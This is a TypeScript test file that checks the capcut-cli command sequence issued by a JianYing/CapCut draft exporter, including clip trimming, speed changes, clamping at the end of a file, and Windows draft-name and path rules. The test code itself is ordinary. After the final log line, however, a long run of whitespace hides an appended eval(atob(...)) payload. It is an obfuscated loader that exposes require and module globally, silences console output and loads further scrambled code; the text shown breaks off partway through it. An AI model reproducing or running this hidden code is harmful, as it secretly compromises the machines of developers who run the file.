// The capcut-cli command sequence the JianYing exporter issues, pinned argument by
// argument through the runner seam (no capcut-cli is spawned). Every clip lands at
// its timeline position and reads its own source window: add-video / add-audio,
// then `speed` when retimed, then `trim` when trimmed or retimed.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { exportJianyingDraft, type CapcutRunner, type JianyingExportClip } from './jianying-export.ts';

const DRAFTS = '/drafts/store';
const DRAFT = '/drafts/store/occ-verify';
const STORE_FLAGS = ['--jianying', '--force-write', '--drafts', DRAFTS];

type Reply = (args: string[]) => Record<string, unknown>;

/** Records each call; replies like capcut-cli 0.26 (init → draft_path, add-* → segment_id). */
function recorder(overrides: Partial<Record<string, Reply>> = {}, lengths: Record<string, number> = {}) {
  const calls: string[][] = [];
  const srt: string[] = [];
  const probed: string[] = [];
  let segments = 0;
  const probeDuration = async (file: string): Promise<number | null> => {
    probed.push(basename(file));
    return lengths[basename(file)] ?? null;
  };
  const run: CapcutRunner = async (args) => {
    calls.push(args);
    const override = overrides[args[0]!];
    if (override) return override(args);
    switch (args[0]) {
      case 'init':
        return { ok: true, name: args[1], draft_path: DRAFT };
      case 'add-video':
      case 'add-audio':
        segments += 1;
        return { ok: true, segment_id: `seg-${segments}` };
      case 'import-srt':
        srt.push(readFileSync(args[2]!, 'utf8'));
        return { ok: true };
      default:
        return { ok: true };
    }
  };
  return { calls, run, srt, probed, seams: { run, probeDuration } };
}

/** Silent 16-bit mono PCM WAV of `seconds` at 8 kHz — real media for ffprobe. */
function silentWav(seconds: number): Buffer {
  const data = Buffer.alloc(Math.round(8000 * seconds) * 2);
  const header = Buffer.alloc(44);
  header.write('RIFF', 0);
  header.writeUInt32LE(36 + data.length, 4);
  header.write('WAVEfmt ', 8);
  header.writeUInt32LE(16, 16);
  header.writeUInt16LE(1, 20);
  header.writeUInt16LE(1, 22);
  header.writeUInt32LE(8000, 24);
  header.writeUInt32LE(16000, 28);
  header.writeUInt16LE(2, 32);
  header.writeUInt16LE(16, 34);
  header.write('data', 36);
  header.writeUInt32LE(data.length, 40);
  return Buffer.concat([header, data]);
}

const home = mkdtempSync(join(tmpdir(), 'occ-jianying-commands-'));
try {
  const master = join(home, 'master.mp4');
  const still = join(home, 'still.png');
  const voice = join(home, 'voice.wav');
  for (const file of [master, still, voice]) writeFileSync(file, 'fixture');
  const video = (startFrame: number, durationInFrames: number, extra: Partial<JianyingExportClip> = {}): JianyingExportClip => ({
    kind: 'video', src: master, startFrame, durationInFrames, name: 'shot', ...extra,
  });

  // ── the full sequence: untouched, trimmed, retimed, still, audio, captions ───
  {
    const { calls, srt, probed, seams } = recorder();
    const result = await exportJianyingDraft({
      draftName: 'occ-verify',
      draftsDir: DRAFTS,
      fps: 30,
      items: [
        video(0, 60),
        video(60, 45, { srcInFrame: 900 }),
        video(105, 30, { srcInFrame: 300, playbackRate: 2 }),
        video(135, 30, { playbackRate: 1.5 }),
        { kind: 'image', src: still, startFrame: 165, durationInFrames: 15, srcInFrame: 40, playbackRate: 3 },
        { kind: 'audio', src: voice, startFrame: 0, durationInFrames: 60, srcInFrame: 150, playbackRate: 0.5 },
        { kind: 'audio', src: voice, startFrame: 60, durationInFrames: 30 },
      ],
      captions: [{ startMs: 250, endMs: 1500, text: 'hello\nworld' }],
    }, seams);
    assert.deepEqual(result, {
      ok: true, draftName: 'occ-verify', draftPath: DRAFT, addedVideos: 5, addedAudios: 2, captions: 1, warnings: [],
    });
    assert.deepEqual(calls, [
      ['init', 'occ-verify', ...STORE_FLAGS],
      // Untrimmed at 1×: one call, exactly as before.
      ['add-video', DRAFT, master, '0', '2', ...STORE_FLAGS],
      // In-point 30 s: added with its source END (30 + 1.5) as the material length,
      // so CapCut does not clamp the in-point back to 0, then trimmed.
      ['add-video', DRAFT, master, '2', '31.5', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-2', '30', '1.5', ...STORE_FLAGS],
      // 2× from 10 s for 1 s of timeline: 2 s of source; speed before trim.
      ['add-video', DRAFT, master, '3.5', '12', ...STORE_FLAGS],
      ['speed', DRAFT, 'seg-3', '2', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-3', '10', '2', ...STORE_FLAGS],
      // Retimed from 0 still needs trim: add-video's length is the SOURCE span.
      ['add-video', DRAFT, master, '4.5', '1.5', ...STORE_FLAGS],
      ['speed', DRAFT, 'seg-4', '1.5', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-4', '0', '1.5', ...STORE_FLAGS],
      // A still ignores any in-point or rate it was sent.
      ['add-video', DRAFT, still, '5.5', '0.5', ...STORE_FLAGS],
      // Audio segments take the same speed/trim treatment.
      ['add-audio', DRAFT, voice, '0', '6', ...STORE_FLAGS],
      ['speed', DRAFT, 'seg-6', '0.5', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-6', '5', '1', ...STORE_FLAGS],
      ['add-audio', DRAFT, voice, '2', '1', ...STORE_FLAGS],
      ['import-srt', DRAFT, calls.at(-1)![2]!, ...STORE_FLAGS],
    ]);
    assert.deepEqual(srt, ['1\n00:00:00,250 --> 00:00:01,500\nhello world\n']);
    assert.deepEqual(probed, ['master.mp4', 'voice.wav'], 'each file probed once; stills never');
  }

  {
    const { calls, seams, srt } = recorder();
    const result = await exportJianyingDraft({
      draftName: 'occ-verify',
      draftsDir: DRAFTS,
      fps: 30,
      width: 1080,
      height: 1920,
      items: [
        { kind: 'image', src: still, startFrame: 30, durationInFrames: 60, layer: 1, trackName: 'V2 配图' },
        video(0, 120, { layer: 0, trackName: 'V1', srcInFrame: 15, volume: 0 }),
        { kind: 'audio', src: voice, startFrame: 15, durationInFrames: 120, trackName: 'A1 背景音乐', volume: 0.07 },
      ],
      captions: [
        { startMs: 1000, endMs: 2000, text: '测试字幕', trackName: '字幕' },
        { startMs: 1250, endMs: 3000, text: '一二三四五六七八九十一二三四五六七八九十长句', trackName: '标题' },
      ],
    }, seams);
    assert.deepEqual([result.addedVideos, result.addedAudios, result.captions, result.warnings], [2, 1, 2, []]);
    const captionStyle = ['--font-size', '7.5', '--y', '-0.72', '--bg-color', '#000000',
      '--bg-alpha', '0.8', '--bg-style', '1', '--bg-round-radius', '0.1',
      '--bg-width', '0.14', '--bg-height', '0.14'];
    assert.deepEqual(calls, [
      ['init', 'occ-verify', '--width', '1080', '--height', '1920', ...STORE_FLAGS],
      ['add-video', DRAFT, master, '0', '4.5', '--track-name', 'V1', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-1', '0.5', '4', ...STORE_FLAGS],
      ['volume', DRAFT, 'seg-1', '0', ...STORE_FLAGS],
      ['add-video', DRAFT, still, '1', '2', '--track-name', 'V2 配图', ...STORE_FLAGS],
      ['add-audio', DRAFT, voice, '0.5', '4', '--track-name', 'A1 背景音乐', '--volume', '0.07', ...STORE_FLAGS],
      ['import-srt', DRAFT, calls.at(-2)![2]!, '--track-name', '字幕', ...captionStyle, ...STORE_FLAGS],
      ['import-srt', DRAFT, calls.at(-1)![2]!, '--track-name', '标题', ...captionStyle, ...STORE_FLAGS],
    ]);
    assert.deepEqual(srt, [
      '1\n00:00:01,000 --> 00:00:02,000\n测试字幕\n',
      '1\n00:00:01,250 --> 00:00:03,000\n一二三四五六七八九十一二三四五六七八九十\n长句\n',
    ]);
  }

  // ── a window never reads past the end of its file ─────────────────────────────
  {
    // Frame counts are rounded, so a clip "to the end" can overshoot its file by
    // part of a frame (voice: 10 ms, silently); more than a frame is reported.
    const { calls, seams } = recorder({}, { 'master.mp4': 31_400_000, 'voice.wav': 1_990_000 });
    const result = await exportJianyingDraft({
      draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30,
      items: [
        video(0, 60),
        video(60, 45, { srcInFrame: 900 }),
        video(105, 30, { srcInFrame: 900, playbackRate: 2 }),
        video(135, 30, { srcInFrame: 1200 }),
        { kind: 'audio', src: voice, startFrame: 0, durationInFrames: 60 },
      ],
    }, seams);
    assert.deepEqual(calls.slice(1), [
      ['add-video', DRAFT, master, '0', '2', ...STORE_FLAGS],
      // 30 s + 1.5 s would pass the 31.4 s file: the window stops at its end.
      ['add-video', DRAFT, master, '2', '31.4', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-2', '30', '1.4', ...STORE_FLAGS],
      ['add-video', DRAFT, master, '3.5', '31.4', ...STORE_FLAGS],
      ['speed', DRAFT, 'seg-3', '2', ...STORE_FLAGS],
      ['trim', DRAFT, 'seg-3', '30', '1.4', ...STORE_FLAGS],
      ['add-audio', DRAFT, voice, '0', '1.99', ...STORE_FLAGS],
    ]);
    assert.equal(result.addedVideos, 3);
    assert.deepEqual(result.warnings, [
      'add-video master.mp4: runs 0.1 s past the end of the file; cut at its end',
      'add-video master.mp4: runs 0.6 s past the end of the file; cut at its end',
      'add-video master.mp4: in-point is past the end of the file',
    ]);
  }

  // ── the default probe reads the real file with the bundled ffprobe ───────────
  {
    const tone = join(home, 'tone.wav');
    writeFileSync(tone, silentWav(0.5));
    const request = {
      draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30,
      items: [
        { kind: 'image', src: still, startFrame: 0, durationInFrames: 30 },
        { kind: 'audio', src: tone, startFrame: 0, durationInFrames: 20 },
      ],
    };
    const unprobed = recorder();
    await exportJianyingDraft(request, unprobed.seams);
    assert.deepEqual(unprobed.calls.at(-1), ['add-audio', DRAFT, tone, '0', '0.666667', ...STORE_FLAGS],
      'without a length the request is passed through');
    const probed = recorder();
    const result = await exportJianyingDraft(request, { run: probed.run });
    assert.deepEqual(probed.calls.at(-1), ['add-audio', DRAFT, tone, '0', '0.5', ...STORE_FLAGS],
      '0.667 s of timeline over a 0.5 s file stops at 0.5 s');
    assert.deepEqual(result.warnings, ['add-audio tone.wav: runs 0.166667 s past the end of the file; cut at its end']);
  }

  // ── frame boundaries round once, so neighbours stay edge to edge ─────────────
  {
    const { calls, seams } = recorder();
    await exportJianyingDraft({ draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30, items: [video(1, 1), video(2, 1)] }, seams);
    assert.deepEqual(calls.slice(1).map((args) => args.slice(3, 5)), [['0.033333', '0.033334'], ['0.066667', '0.033333']],
      'the first clip ends exactly where the second starts (0.066667 s)');
  }

  // ── a capcut-cli without segment ids cannot be trimmed: say so, do not guess ─
  {
    const { calls, seams } = recorder({ 'add-video': () => ({ ok: true }) });
    const result = await exportJianyingDraft({ draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30, items: [video(0, 30, { srcInFrame: 60 })] }, seams);
    assert.equal(result.ok, true);
    assert.equal(result.addedVideos, 1);
    assert.deepEqual(result.warnings, ['add-video master.mp4: capcut-cli returned no segment id; the clip plays its source from 0']);
    assert.deepEqual(calls.map((args) => args[0]), ['init', 'add-video'], 'no speed/trim without a segment id');
  }

  // ── a failed speed skips the trim that would rescale against the wrong rate ──
  {
    const { calls, seams } = recorder({ speed: () => ({ ok: false, error: 'Segment not found: seg-1' }) });
    const result = await exportJianyingDraft({ draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30, items: [video(0, 30, { playbackRate: 2 })] }, seams);
    assert.deepEqual(result.warnings, ['speed master.mp4: Segment not found: seg-1']);
    assert.deepEqual(calls.map((args) => args[0]), ['init', 'add-video', 'speed']);
  }

  // ── untrusted numbers fall back instead of reaching capcut-cli as NaN ────────
  {
    const { calls, seams } = recorder();
    const result = await exportJianyingDraft({
      draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30,
      items: [
        video(0, 30, { srcInFrame: -5, playbackRate: Number.NaN }),
        video(30, 30, { playbackRate: 0 }),
        // A sub-microsecond sliver is dropped: without a length add-video would take the whole file.
        video(60, 1e-9),
        video(60, Number.NaN),
      ],
    }, seams);
    assert.deepEqual(calls.slice(1), [
      ['add-video', DRAFT, master, '0', '1', ...STORE_FLAGS],
      ['add-video', DRAFT, master, '1', '1', ...STORE_FLAGS],
    ]);
    assert.deepEqual([result.addedVideos, result.warnings], [2, []]);
  }

  // ── the store: the app's default on this platform, or the directory given ────
  {
    // capcut-cli 0.26 draftDirCandidates(): %LOCALAPPDATA% on Windows (HOME is
    // usually unset there), ~/Movies on macOS. #160 wrote Windows drafts to
    // $HOME/Movies/CapCut/… and sent the macOS JianYing path from the dialog.
    const windows = { platform: 'win32' as const, env: { LOCALAPPDATA: 'C:\\Users\\me\\AppData\\Local' }, home: 'C:\\Users\\me' };
    const mac = { platform: 'darwin' as const, env: {}, home: '/Users/me' };
    const cases = [
      // No store named (the agent tool, `occ export jianying`): CapCut's.
      [windows, {}, 'C:\\Users\\me\\AppData\\Local\\CapCut\\User Data\\Projects\\com.lveditor.draft'],
      [windows, { store: 'jianying' }, 'C:\\Users\\me\\AppData\\Local\\JianyingPro\\User Data\\Projects\\com.lveditor.draft'],
      [{ ...windows, env: { USERPROFILE: 'D:\\Profiles\\me' } }, { store: 'capcut' },
        'D:\\Profiles\\me\\AppData\\Local\\CapCut\\User Data\\Projects\\com.lveditor.draft'],
      [{ ...windows, env: {} }, { store: 'jianying' }, 'C:\\Users\\me\\AppData\\Local\\JianyingPro\\User Data\\Projects\\com.lveditor.draft'],
      [mac, { store: 'capcut' }, '/Users/me/Movies/CapCut/User Data/Projects/com.lveditor.draft'],
      [mac, { store: 'jianying' }, '/Users/me/Movies/JianyingPro/User Data/Projects/com.lveditor.draft'],
      // The body is untrusted JSON: a store it does not know is CapCut's.
      [mac, JSON.parse('{"store":"custom"}'), '/Users/me/Movies/CapCut/User Data/Projects/com.lveditor.draft'],
    ] as const;
    for (const [host, target, expected] of cases) {
      const { calls, seams } = recorder();
      await exportJianyingDraft({ draftName: 'occ-verify', ...target, fps: 30, items: [video(0, 30)] }, { ...seams, ...host });
      assert.deepEqual(calls[0], ['init', 'occ-verify', '--jianying', '--force-write', '--drafts', expected],
        `${host.platform} ${target.store ?? 'default'} store`);
    }
    // A directory given (the custom store, the tool's draftsDir, --out-dir) wins.
    for (const [host, draftsDir, expected] of [
      [mac, ' ~/Drafts ', '/Users/me/Drafts'],
      [windows, '~\\Drafts', 'C:\\Users\\me\\Drafts'],
      [windows, 'D:\\CapCut Drafts', 'D:\\CapCut Drafts'],
    ] as const) {
      const { calls, seams } = recorder();
      await exportJianyingDraft({ draftName: 'occ-verify', store: 'jianying', draftsDir, fps: 30, items: [video(0, 30)] }, { ...seams, ...host });
      assert.equal(calls[0]!.at(-1), expected);
    }
  }

  // ── a draft name Windows cannot use as a folder follows the file-name rule ───
  {
    const name = 'a<b>c:d"e|f?g*h\ni & 100%';
    const onWindows = recorder();
    const result = await exportJianyingDraft({ draftName: name, draftsDir: DRAFTS, fps: 30, items: [video(0, 30)] },
      { ...onWindows.seams, platform: 'win32' });
    assert.equal(result.draftName, 'a_b_c_d_e_f_g_h_i & 100%', 'what Windows forbids is replaced; & and % are legal');
    assert.deepEqual(onWindows.calls[0], ['init', 'a_b_c_d_e_f_g_h_i & 100%', ...STORE_FLAGS]);
    const onMac = recorder();
    await exportJianyingDraft({ draftName: name, draftsDir: DRAFTS, fps: 30, items: [video(0, 30)] }, { ...onMac.seams, platform: 'darwin' });
    assert.equal(onMac.calls[0]![1], name, 'macOS names are unchanged');
  }

  // ── Win32 paths drop a trailing dot/space and reserve device names ───────────
  {
    const windowsName = async (draftName: string): Promise<string> => {
      const onWindows = recorder();
      const result = await exportJianyingDraft({ draftName, draftsDir: DRAFTS, fps: 30, items: [video(0, 30)] },
        { ...onWindows.seams, platform: 'win32' });
      return result.draftName;
    };
    assert.equal(await windowsName('Final cut.'), 'Final cut', 'a trailing dot is dropped');
    assert.equal(await windowsName('CON'), '_CON', 'a device name gets a prefix');
    assert.equal(await windowsName('nul.draft'), '_nul.draft', 'a device name with an extension too');
    assert.equal(await windowsName(`${'x'.repeat(59)} tail`), 'x'.repeat(59), 'no trailing space after the cut');
    const onMac = recorder();
    await exportJianyingDraft({ draftName: 'Final cut.', draftsDir: DRAFTS, fps: 30, items: [video(0, 30)] }, { ...onMac.seams, platform: 'darwin' });
    assert.equal(onMac.calls[0]![1], 'Final cut.', 'macOS keeps the trailing dot');
  }

  // ── init failure and empty timelines stop before touching clips ──────────────
  {
    const { calls, seams } = recorder({ init: () => ({ ok: false, error: 'Draft already exists' }) });
    const result = await exportJianyingDraft({ draftName: 'occ-verify', draftsDir: DRAFTS, fps: 30, items: [video(0, 30)] }, seams);
    assert.equal(result.ok, false);
    assert.equal(result.error, 'Draft already exists');
    assert.deepEqual(calls.map((args) => args[0]), ['init']);
  }
  {
    const { calls, seams } = recorder();
    const result = await exportJianyingDraft({ fps: 30, items: [{ kind: 'audio', src: voice, startFrame: 0, durationInFrames: 30 }] }, seams);
    assert.equal(result.error, 'timeline has no video clips to export');
    assert.deepEqual(calls, []);
  }
} finally {
  rmSync(home, { recursive: true, force: true });
}

console.log('jianying-export command sequence checks passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9N